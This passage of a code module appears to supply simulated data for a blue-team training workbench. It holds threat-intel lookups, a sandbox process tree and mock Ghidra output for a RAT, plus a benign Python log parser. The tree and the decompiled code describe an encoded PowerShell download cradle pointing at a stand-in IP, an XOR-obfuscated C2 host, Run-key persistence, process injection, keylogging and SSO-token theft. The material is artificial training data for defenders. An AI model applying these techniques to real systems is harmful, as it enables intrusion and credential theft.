      { name: 'AbuseIPDB', result: 'Confidence 98% (simulated)' },
      { name: 'GreyNoise', result: 'Malicious C2 Infrastructure' },
      { name: 'AlienVault OTX', result: 'Pulse: DarkLedger RAT 2026' },
      { name: 'Shodan', result: 'Open: 4443/tcp (TLS self-signed)' },
    ],
  },
  {
    indicator: 'sync-edge.cobalt-relay.example',
    type: 'Domain (RFC 2606 Sim)',
    score: '18 / 89',
    ratio: 20,
    family: 'Dynamic DNS Relay (Age: 4 days)',
    verdict: 'SUSPICIOUS',
    tags: ['young-domain', 'low-ttl', 'cobalt-lookalike', 'no-dmarc'],
    engines: [
      { name: 'URLhaus', result: 'Listed — RAT C2 Beacon' },
      { name: 'Cisco Umbrella', result: 'Newly Observed Domain' },
      { name: 'Google Safe Browsing', result: 'Pending Review (blind spot)' },
    ],
  },
];

export const SANDBOX_TREE = [
  {
    pid: 1840,
    name: 'explorer.exe',
    user: 'CORP\\m.patel',
    depth: 0,
    tag: 'BENIGN PARENT',
    sev: 'INFO' as const,
    detail: 'User double-clicked Q3_Invoice_Reconcile.pdf.lnk inside Downloads.',
  },
  {
    pid: 3720,
    name: 'cmd.exe /c start /min',
    user: 'CORP\\m.patel',
    depth: 1,
    tag: 'LNK LAUNCHER',
    sev: 'MEDIUM' as const,
    detail: 'Minimized wrapper spawns PowerShell with hidden window flags.',
  },
  {
    pid: 3904,
    name: 'powershell.exe -NoP -W Hidden -Enc ...',
    user: 'CORP\\m.patel',
    depth: 2,
    tag: 'STAGE-1 CRADLE',
    sev: 'HIGH' as const,
    detail: 'Downloads stage.ps1 from https://203.0.113.77:8443/stage.ps1 into memory.',
  },
  {
    pid: 4812,
    name: 'svch0st_upd.exe --silent',
    user: 'CORP\\m.patel',
    depth: 3,
    tag: 'QUASAR-STYLE RAT',
    sev: 'CRITICAL' as const,
    detail: 'Drops update_helper.dll, writes HKCU Run\\WinTelemetrySync, opens TCP/4443 beacon.',
  },
  {
    pid: 4812,
    name: '└─ VirtualAllocEx → explorer.exe (PID 6128)',
    user: 'INJECTED THREAD',
    depth: 4,
    tag: 'PROCESS INJECTION',
    sev: 'CRITICAL' as const,
    detail: 'Installs keylogger hook & reads clipboard + browser SSO token cache.',
  },
  {
    pid: 4812,
    name: '└─ reg.exe ADD HKCU\\...\\Run\\WinTelemetrySync',
    user: 'CORP\\m.patel',
    depth: 4,
    tag: 'PERSISTENCE',
    sev: 'HIGH' as const,
    detail: 'Establishes user-mode persistence surviving system reboot.',
  },
];

export const GHIDRA_DECOMPILED = `// Ghidra 11.x Decompiler Output (Simulated Lab Artifact)
// Binary:  svch0st_upd.exe  |  Entry: DarkLedger.BeaconClient::InitConfig()
// Notice:  C2 hostname is single-byte XOR obfuscated (key = 0x5A)!
//          Paste the byte array into CyberChef -> XOR Brute-Force or Key 0x5A.

undefined4 FUN_004018a0(void) {
  byte key = 0x5a;  // Single-byte rolling mask
  byte enc_c2_host[30] = {
    0x29, 0x23, 0x34, 0x39, 0x77, 0x3F, 0x3E, 0x3D, 0x3F, 0x74,
    0x39, 0x35, 0x38, 0x3B, 0x36, 0x2E, 0x77, 0x28, 0x3F, 0x36,
    0x3B, 0x23, 0x74, 0x3F, 0x22, 0x3B, 0x37, 0x2A, 0x36, 0x3F
  };

  char c2_host[31];
  for (int i = 0; i < 30; i = i + 1) {
    c2_host[i] = (char)(enc_c2_host[i] ^ key);  // Decodes C2 domain in memory
  }
  c2_host[30] = '\\0';

  // Primary C2 beacon port (fallback 6667 blocked by FW-EDGE-01)
  uint16_t port = 0x115b;  // 4443 decimal
  int interval_ms = 45000; // 45-second jittered heartbeat

  // Persistence: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WinTelemetrySync
  RegisterRunKey("WinTelemetrySync", GetModulePath(), "--silent");
  CreateMutexA(NULL, 1, "Global\\\\QL_RAT_2026_MUTEX");

  // Begin reverse TCP + self-signed TLS session
  return ConnectAndBeacon(c2_host, port, interval_ms, "/api/v2/beacon");
}`;

export const GHIDRA_XOR_PAYLOAD =
  '29 23 34 39 77 3F 3E 3D 3F 74 39 35 38 3B 36 2E 77 28 3F 36 3B 23 74 3F 22 3B 37 2A 36 3F';

export const PYTHON_PARSER_SCRIPT = `#!/usr/bin/env python3
"""
parse_logs.py — BlueTeam Workbench SIEM Log Normalization ETL
Converts messy, unstructured custom application logs into ECS-lite JSON
ready for Splunk HEC, Microsoft Sentinel, ELK Logstash, or NXLog ingestion.
Zero external dependencies (Python 3.10+ stdlib only).
"""

import json
import re
import sys
from pathlib import Path

PATTERNS = {
    "timestamp": re.compile(r"(\\d{4}-\\d{2}-\\d{2}[T ]\\d{2}:\\d{2}:\\d{2}(?:\\.\\d+)?Z?)"),
    "severity": re.compile(r"\\b(CRIT(?:ICAL)?|ERR(?:OR)?|WARN(?:ING)?|ALERT|HIGH|INFO|DEBUG)\\b", re.I),
    "component": re.compile(r"\\[([A-Za-z0-9_.-]+)\\]"),
    "host": re.compile(r"(?:host|node|wkst)[=: ]+([A-Z0-9-]+)", re.I),
    "user": re.compile(r"(?:user|acct|usr)[=: ]+([a-zA-Z0-9._\\\\-]+)", re.I),
    "pid": re.compile(r"\\bpid[=: ]+(\\d{2,6})\\b", re.I),
    "ip_port": re.compile(r"(\\d{1,3}(?:\\.\\d{1,3}){3})(?::(\\d{1,5}))?"),
    "b64_blob": re.compile(r"\\b([A-Za-z0-9+/]{24,}={0,2})\\b"),
}

def normalize_line(raw: str) -> dict:
    raw = raw.strip()
    sev_m = PATTERNS["severity"].search(raw)
    sev = (sev_m.group(1) if sev_m else "INFO").upper()
    if sev.startswith("CRIT") or sev == "ALERT":
        severity = "CRITICAL"
    elif sev.startswith("ERR") or sev == "HIGH":
        severity = "HIGH"
    elif sev.startswith("WARN"):
        severity = "MEDIUM"
    else:
        severity = "INFO"

    ip_m = PATTERNS["ip_port"].search(raw)
    ts_m = PATTERNS["timestamp"].search(raw)
    comp_m = PATTERNS["component"].search(raw)
    host_m = PATTERNS["host"].search(raw)
    user_m = PATTERNS["user"].search(raw)
    pid_m = PATTERNS["pid"].search(raw)
    b64_m = PATTERNS["b64_blob"].search(raw)

    return {
        "schema_version": "ecs-lite/1.0",
        "ingest_pipeline": "nxlog-python-etl",
        "timestamp": ts_m.group(1).replace(" ", "T") if ts_m else "unknown",
        "severity": severity,
        "component": comp_m.group(1) if comp_m else "custom_app",
        "host": host_m.group(1) if host_m else "unknown",
        "user": user_m.group(1) if user_m else None,
        "pid": int(pid_m.group(1)) if pid_m else None,
        "encoded_payload": b64_m.group(1) if b64_m else None,
        "dst_ip": ip_m.group(1) if ip_m else None,
        "dst_port": int(ip_m.group(2)) if (ip_m and ip_m.group(2)) else None,
        "raw_message": re.sub(r"^.*?(?:->|::|\\|)\\s*", "", raw),
    }

def main() -> None:
    src = Path(sys.argv[1]) if len(sys.argv) > 1 else Path("sample_data/custom_app_logs.txt")
    parsed = [normalize_line(line) for line in src.read_text().splitlines() if line.strip()]
    print(json.dumps(parsed, indent=2))

if __name__ == "__main__":
    main()
`;
